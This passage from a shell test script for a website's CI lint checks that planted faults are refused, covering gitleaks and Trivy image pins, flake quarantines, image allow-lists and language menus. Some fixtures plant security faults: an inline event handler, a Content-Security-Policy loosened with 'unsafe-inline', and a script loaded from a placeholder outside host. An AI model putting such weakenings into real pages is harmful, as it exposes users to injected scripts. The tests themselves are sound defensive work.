  y = y.replace(/      if \[ "\$CI_PIPELINE_SOURCE" = schedule \]; then vuln_exit="--exit-code 1"; else vuln_exit="--exit-code 0"; fi\n/, "      # CI_PIPELINE_SOURCE = schedule fails on a CVE, anything else does not\n      vuln_exit=\"--exit-code 1\"\n");'
trivy_case "(d-s1d) scan:trivy never failing on a vulnerability, not even on the schedule, fails" 1 '
  y = y.replace("then vuln_exit=\"--exit-code 1\"; else", "then vuln_exit=\"--exit-code 0\"; else");'
rm -f "$cspjs.trivy"

# Cases (f2a)-(f2e) (ALL-F2, #138): private-details runs the same gitleaks release as scan:gitleaks (its comment says
# so), but pins it a second time from a variable-prefixed image name Renovate cannot see. The lint must refuse, naming
# gitleaks: a bump of one pin alone (by tag, by digest), one pin deleted (either job), and a second pin that is only
# in a comment (the private-details image replaced by another, its old pin kept in a comment), which is no pin.
gl_pins_case() { # gl_pins_case <label> <js: edits y>
  F=.gitlab-ci.yml JS="$2" node -e '
    const fs = require("fs"); let y = fs.readFileSync(process.env.F, "utf8"); const before = y;
    y = new Function("y", process.env.JS + "; return y;")(y);
    if (y === before) { console.error("the edit changed nothing"); process.exit(3); }
    fs.writeFileSync(process.env.F, y);
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out
  if [ "$rc" -eq 1 ] && grep -qi gitleaks "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming gitleaks)"; sed 's/^/     /' "$out"; failed=1
  fi
  git reset -q --hard HEAD~1
}
gl_pins_case "(f2a) private-details pinning another gitleaks version than scan:gitleaks" '
  y = y.replace(/(\$CI_IMAGE_CACHE_GHCR\/gitleaks\/gitleaks:)v[0-9.]+/, "$1v8.99.0");'
gl_pins_case "(f2b) private-details pinning another gitleaks digest than scan:gitleaks" '
  y = y.replace(/(\$CI_IMAGE_CACHE_GHCR\/gitleaks\/gitleaks:\S+@sha256:)[0-9a-f]{8}/, (m, a) => a + "00000000");'
gl_pins_case "(f2c) private-details with no gitleaks pin" '
  y = y.replace(/\$CI_IMAGE_CACHE_GHCR\/gitleaks\/gitleaks:\S+/, "$CI_IMAGE_CACHE_GHCR/other/tool:1.0.0@sha256:" + "0".repeat(64));'
gl_pins_case "(f2d) scan:gitleaks with no gitleaks pin" '
  y = y.replace(/ghcr\.io\/gitleaks\/gitleaks:\S+/, "ghcr.io/other/tool:1.0.0@sha256:" + "0".repeat(64));'
gl_pins_case "(f2e) the second gitleaks pin only in a comment" '
  y = y.replace(/(\n  image:\n    name: )(\$CI_IMAGE_CACHE_GHCR\/gitleaks\/gitleaks:\S+)/, "\n  # was $2$1$CI_IMAGE_CACHE_GHCR/other/tool:1.0.0@sha256:" + "0".repeat(64));'

# Cases (f-sec12a)-(f-sec12i) (SEC-12, #138): tools/ci/flake-gate.sh counts as a quarantine only a call that starts a
# line, `await quarantined("#<issue>",` (indent allowed); the lint refuses any other `quarantined("#` in tools/ci/*.mjs,
# so nothing hides a text the gate would misread. The gate cases plant one line in a file of their own beside a
# flakes.md of one flake at three sightings linking #777: no quarantine is counted from a comment, a string, a template
# literal or a call after other code (exit 1, not-quarantined), and an anchored call is (exit 0). The lint cases append
# the line to a tracked test file and want the lint to name the file and quarantined.
cat > docs/flakes.md <<'MD'
# Flakes

## made-up check: it times out [#777](https://example.invalid/issues/777)

- 2026-11-01 · aaaaaaa · job one · timed out
- 2026-11-02 · bbbbbbb · job two · timed out
- 2026-11-03 · ccccccc · job three · timed out
MD
git add -f docs/flakes.md
git -c user.name=t -c user.email=t@t commit -q -m "one flake at three sightings"
flake_case() { # flake_case <label> <want: 0 or 1> <lines planted in tools/ci/zz-flake-fixture.mjs>
  printf '%s\n' "$3" > tools/ci/zz-flake-fixture.mjs
  git add -f tools/ci/zz-flake-fixture.mjs
  git -c user.name=t -c user.email=t@t commit -q -m "$1"
  rc=0
  sh tools/ci/flake-gate.sh > "$out" 2>&1 || rc=$?
  if [ "$rc" -eq "$2" ]; then
    echo "ok   $1 (exit $rc)"
  else
    echo "FAIL $1 (exit $rc, want $2)"; sed 's/^/     /' "$out"; failed=1
  fi
  git reset -q --hard HEAD~1
}
flake_case "(f-sec12a) quarantined(\"#777\", in a line comment is not a quarantine" 1 '// await quarantined("#777", ["firefox"], "made-up check", async () => {});'
flake_case "(f-sec12b) quarantined(\"#777\", in a block comment is not a quarantine" 1 '/*
 await quarantined("#777", ["firefox"], "made-up check")
 */'
flake_case "(f-sec12c) a trailing // quarantined(\"#777\", after /\"/ is not a quarantine" 1 'export const re = /"/; // quarantined("#777", ["firefox"], "made-up check")'
flake_case "(f-sec12d) quarantined(\"#777\") in a string is not a quarantine" 1 "export const s = 'quarantined(\"#777\")';"
flake_case "(f-sec12e) quarantined(\"#777\", in a template literal is not a quarantine" 1 'export const t = `await quarantined("#777", [])`;'
flake_case "(f-sec12f) a real call placed after other code on its line is not a quarantine" 1 'export const re = /[/*]/; await quarantined("#777", ["firefox"], "made-up check", async () => {});'
flake_case "(f-sec12g) an anchored await quarantined(\"#777\", call is a quarantine (control)" 0 'await quarantined("#777", ["firefox"], "made-up check", async () => {});'
flake_case "(f-sec12h) an indented anchored await quarantined(\"#777\", call is a quarantine (control)" 0 '  await quarantined("#777", ["firefox"], "made-up check", async () => {});'
git reset -q --hard HEAD~1
flake_lint_case() { # flake_lint_case <label> <want: 0 or 1> <line appended to tools/ci/dates-test.mjs>
  printf '%s\n' "$3" >> tools/ci/dates-test.mjs
  commit_all "$1"
  lint_to_out
  if [ "$2" -eq 1 ] && [ "$rc" -eq 1 ] && grep -i quarantined "$out" | grep -q 'dates-test\.mjs'; then
    echo "ok   $1 fails"
  elif [ "$2" -eq 0 ] && [ "$rc" -eq 0 ]; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 (exit $rc, want $2: 1 naming dates-test.mjs and quarantined, 0 passing)"; sed 's/^/     /' "$out"; failed=1
  fi
  git reset -q --hard HEAD~1
}
flake_lint_case "(f-sec12i) the lint refusing quarantined(\"#777\") in a string" 1 "export const s7 = 'quarantined(\"#777\")';"
flake_lint_case "(f-sec12j) the lint refusing quarantined(\"#777\", in a template literal" 1 'export const t7 = `await quarantined("#777", [])`;'
flake_lint_case "(f-sec12k) the lint refusing a real call after other code on its line" 1 'export const re7 = /[/*]/; await quarantined("#777", ["firefox"], "made-up check", async () => {});'
flake_lint_case "(f-sec12l) the lint refusing quarantined(\"#777\", in a line comment" 1 '// await quarantined("#777", ["firefox"], "made-up check")'
flake_lint_case "(f-sec12m) the lint accepting an anchored await quarantined(\"#777\", call (control)" 0 'await quarantined("#777", ["firefox"], "made-up check", async () => {});'

# Section "the Milky Way is drawn" (#119; cases gal1-gal11): every galaxy*.webp the tree tracks must be one of the two
# shipped pictures, by git blob hash (an allow-list, so a re-encoded, cropped or renamed Gaia file, or any third-party
# galaxy picture, is refused and named); Gaia's own two blobs are refused as Gaia's. The committed tree passes.
galaxy_case() { # galaxy_case <label> <want: 0 or 1> <text the refusal names>; the change is made, uncommitted, before
  commit_all "$1"
  lint_to_out milkyway
  if [ "$2" -eq 1 ] && [ "$rc" -eq 1 ] && grep -q -- "$3" "$out"; then
    echo "ok   $1 fails"
  elif [ "$2" -eq 0 ] && [ "$rc" -eq 0 ]; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 (exit $rc, want $2: 1 naming $3, 0 passing)"; sed 's/^/     /' "$out"; failed=1
  fi
  git reset -q --hard HEAD~1
}
galaxy_case "(gal1) the two shipped galaxy pictures (control)" 0 -
printf 'not the shipped picture' > assets/img/install/galaxy-wide.webp
galaxy_case "(gal2) a galaxy*.webp with other bytes beside the shipped ones" 1 'assets/img/install/galaxy-wide.webp'
mkdir -p assets/img/docs
printf 'a third-party galaxy, renamed' > assets/img/docs/milkyway-galaxy-4k.webp
galaxy_case "(gal3) a galaxy*.webp with other bytes in another folder" 1 'assets/img/docs/milkyway-galaxy-4k.webp'
printf 'the shipped name, other bytes' > assets/img/install/galaxy-2k.webp
galaxy_case "(gal4) a shipped picture's name over other bytes" 1 'assets/img/install/galaxy-2k.webp'
if git -C "$root" cat-file -e e283e71534d7ec5bbc8fcad8ad44317321d89c47 2>/dev/null; then
  git -C "$root" cat-file blob e283e71534d7ec5bbc8fcad8ad44317321d89c47 > assets/img/install/galaxy.webp
  galaxy_case "(gal5) Gaia's picture under the shipped name" 1 "Gaia's picture"
else
  echo "ok   (gal5) Gaia's blob is not in this clone: not run"
fi
if git -C "$root" cat-file -e 5a10103ca37f94141a4b02e9e11bd2c5645097f1 2>/dev/null; then
  git -C "$root" cat-file blob 5a10103ca37f94141a4b02e9e11bd2c5645097f1 > assets/img/install/galaxy.webp
  galaxy_case "(gal5b) Gaia's other picture under the shipped name" 1 "Gaia's picture"
else
  echo "ok   (gal5b) Gaia's second blob is not in this clone: not run"
fi
printf 'other bytes, a space in the name' > "assets/img/docs/my galaxy.webp"
galaxy_case "(gal6) a galaxy*.webp with other bytes and a space in its name" 1 'assets/img/docs/my galaxy.webp'
printf 'other bytes, a non-ASCII name' > "assets/img/docs/galáxia-galaxy.webp"
galaxy_case "(gal7) a galaxy*.webp with other bytes and a non-ASCII name" 1 'assets/img/docs/galáxia-galaxy.webp'
printf 'other bytes, upper-case name' > assets/img/docs/MILKY-GALAXY.WEBP
galaxy_case "(gal8) a GALAXY*.WEBP with other bytes in upper case" 1 'assets/img/docs/MILKY-GALAXY.WEBP'
printf 'other bytes, mixed-case name' > assets/img/docs/Galaxy.Webp
galaxy_case "(gal8b) a Galaxy.Webp with other bytes in mixed case" 1 'assets/img/docs/Galaxy.Webp'
printf 'other bytes, upper-case prefix' > assets/img/docs/GALAXY-x.webp
galaxy_case "(gal8c) a GALAXY-x.webp with other bytes and an upper-case prefix" 1 'assets/img/docs/GALAXY-x.webp'
if git -C "$root" cat-file -e e283e71534d7ec5bbc8fcad8ad44317321d89c47 2>/dev/null; then
  git -C "$root" cat-file blob e283e71534d7ec5bbc8fcad8ad44317321d89c47 > assets/img/docs/sky.png
  galaxy_case "(gal9) Gaia's picture under a non-galaxy name and another extension" 1 "Gaia's picture"
else
  echo "ok   (gal9) Gaia's blob is not in this clone: not run"
fi
name=$(printf 'assets/img/docs/galaxy\n.webp_'); name=${name%_}
printf 'other bytes, a newline in the name' > "$name"
galaxy_case "(gal10) a galaxy*.webp with a newline in its name" 1 'holds a newline'
name=$(printf 'assets/img/docs/galaxy\na\t.webp_'); name=${name%_}
printf 'other bytes, a newline and a tab in the name' > "$name"
galaxy_case "(gal11) a galaxy*.webp with a newline and a tab in its name" 1 'holds a newline'

# Cases for #186 and #199 (the eleventh audit's ALL-F4, SEC-1 and ALL-F1): the built languages are the ones in
# tools/i18n/languages.json (built: true), and three hand-kept copies of that list must follow it.
# langs_built: the built languages, from the list, one line
langs_built() {
  node -e 'const l = require("./tools/i18n/languages.json"); console.log(Object.keys(l).filter((k) => l[k] && l[k].built === true).join(" "))'
}
# Cases (lm1)-(lm2), ALL-F4: the language menu in index.html (the <nav class="langs"> list) has a link for each built
# language, no more and no fewer. The pages are rebuilt from index.html (node tools/pages.mjs) after the edit, so the
# case is judged by the menu check, not by a stale generated page. The checks live in the csp section, which alone runs; the refusal must name the menu and the language.
menu_case() {
  node -e '
    const fs = require("fs"); let t = fs.readFileSync("index.html", "utf8"); const n = process.argv[1] === "drop"
      ? t.replace(/<li><a data-lang="ja"[^]*?<\/a><\/li>/, "")
      : t.replace("</ul></nav>", "<li><a href=\"./\" data-lang=\"xx\" hreflang=\"xx\" lang=\"xx\">XX · Test</a></li></ul></nav>");
    if (n === t) process.exit(1); fs.writeFileSync("index.html", n);
  ' "$2" || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  node tools/pages.mjs > /dev/null
  commit_all "$1"
  lint_to_out csp
  if [ "$rc" -eq 1 ] && grep -i 'menu' "$out" | grep -q "$3"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 with a line naming the language menu and $3)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
menu_case "(lm1) a built language (ja) missing from the menu in index.html" drop ja
menu_case "(lm2) a language that is not built (xx) in the menu in index.html" add xx

# Cases (lp1)-(lp5), SEC-1: the policy meta, the outside-load check and the inline-handler check judge every built
# language's page, taken from the list, not index.html and de/index.html alone. A fault planted in the page is made
# by hand (the page is then not what tools/pages.mjs writes, so the cases run the one section that judges it: csp for
# the policy and the handlers, loads for an outside load) and must be refused naming that page. (lp0) is the control:
# the same fault in de/index.html, which the checks already cover.
lang_fault() {
  case "$1" in
    handler) node -e 'const fs = require("fs"); const f = process.argv[1]; const t = fs.readFileSync(f, "utf8"); const n = t.replace(/<a data-lang=/, "<a onclick=\"void 0\" data-lang="); if (n === t) process.exit(1); fs.writeFileSync(f, n)' "$2/index.html" ;;
    policy) node -e 'const fs = require("fs"); const f = process.argv[1]; const t = fs.readFileSync(f, "utf8"); const n = t.replace(/(script-src )/, "$1\x27unsafe-inline\x27 "); if (n === t) process.exit(1); fs.writeFileSync(f, n)' "$2/index.html" ;;
    load) plant x "$2/index.html" '<script src="https://cdn.example.invalid/x.js"></script>' ;;
    ref) plant x "$2/index.html" '<script src="orbit-missing-199.js"></script>' ;;
    gaia) plant x "$2/index.html" '<p>Picture credit: Gaia DPAC</p>' ;;
  esac
}
lang_case() {
  lang_fault "$2" "$3" || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out "$4"
  if [ "$rc" -eq 1 ] && grep "$3/index.html" "$out" | grep -q -- "$5"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 with a line naming $3/index.html and \"$5\")"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
lang_case "(lp0) an inline handler in de/index.html (control)" handler de csp "inline event handler"
lang_case "(lp1) an outside script load in ja/index.html" load ja loads "loads "
lang_case "(lp2) a changed policy meta (script-src 'unsafe-inline') in ja/index.html" policy ja csp "unsafe-inline"
for l in $(langs_built); do
  lang_case "(lp3) an inline handler in $l/index.html" handler "$l" csp "inline event handler"
done
# (lp4) a language added to the list later: the same fault in its page is refused, named from the list
node -e 'const fs = require("fs"); const f = "tools/i18n/languages.json"; const l = JSON.parse(fs.readFileSync(f, "utf8")); l.xx = { ...l.ja, name: "Test", english: "Test" }; fs.writeFileSync(f, JSON.stringify(l, null, 1) + "\n")'
cp -R ja xx
commit_all "(lp4) a language xx added to the list, its page a copy of ja"
lang_case "(lp4) an inline handler in the page of a language added to the list (xx)" handler xx csp "inline event handler"
git reset -q --hard HEAD~1

# Cases (la1)-(la2), ALL-F1: the allowlist entry in .private-details-allow.toml for each language's install page
# (the alternation in ^(de|fr|…)/index\.html$) names exactly the built languages: one dropped from it, or one
# not built added to it, fails and names the file and the language.
allow_case() {
  node -e '
    const fs = require("fs"); const f = ".private-details-allow.toml"; const t = fs.readFileSync(f, "utf8");
    const n = t.replace(/\^\(de\|[^)]*\)\/index/, (m) => process.argv[1] === "drop" ? m.replace("|ar", "") : m.replace(")/index", "|ko)/index"));
    if (n === t) process.exit(1); fs.writeFileSync(f, n);
  ' "$2" || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out csp
  if [ "$rc" -eq 1 ] && grep '\.private-details-allow\.toml' "$out" | grep -qw "$3"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 with a line naming .private-details-allow.toml and $3)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
allow_case "(la1) a built language (ar) missing from the allowlist entry" drop ar
allow_case "(la2) a language that is not built (ko) in the allowlist entry" add ko

# Cases (lr0)-(lr2) and (lg0)-(lg2), #199: the local src/href check (refs section) and the Gaia licence check (milkyway
# section) judge every built language's page, not index.html and de/index.html alone. Each fault is planted by hand in one
# page and the case runs the one section that judges it; the refusal must be the whole line for that page. (lr0) and (lg0)
# are the controls: the same fault in de/index.html, which both checks already cover.
lang_case "(lr0) a missing local script in de/index.html (control)" ref de refs "-> orbit-missing-199.js is missing"
lang_case "(lr1) a missing local script in ja/index.html" ref ja refs "-> orbit-missing-199.js is missing"
lang_case "(lr2) a missing local script in ar/index.html" ref ar refs "-> orbit-missing-199.js is missing"
lang_case "(lg0) a Gaia mention in de/index.html (control)" gaia de milkyway "still mentions Gaia or its CC BY-NC 3.0 IGO licence"
lang_case "(lg1) a Gaia mention in fr/index.html" gaia fr milkyway "still mentions Gaia or its CC BY-NC 3.0 IGO licence"
lang_case "(lg2) a Gaia mention in zh-Hans/index.html" gaia zh-Hans milkyway "still mentions Gaia or its CC BY-NC 3.0 IGO licence"

rm -f "$cspjs"

rm -f "$out"

exit "$failed"
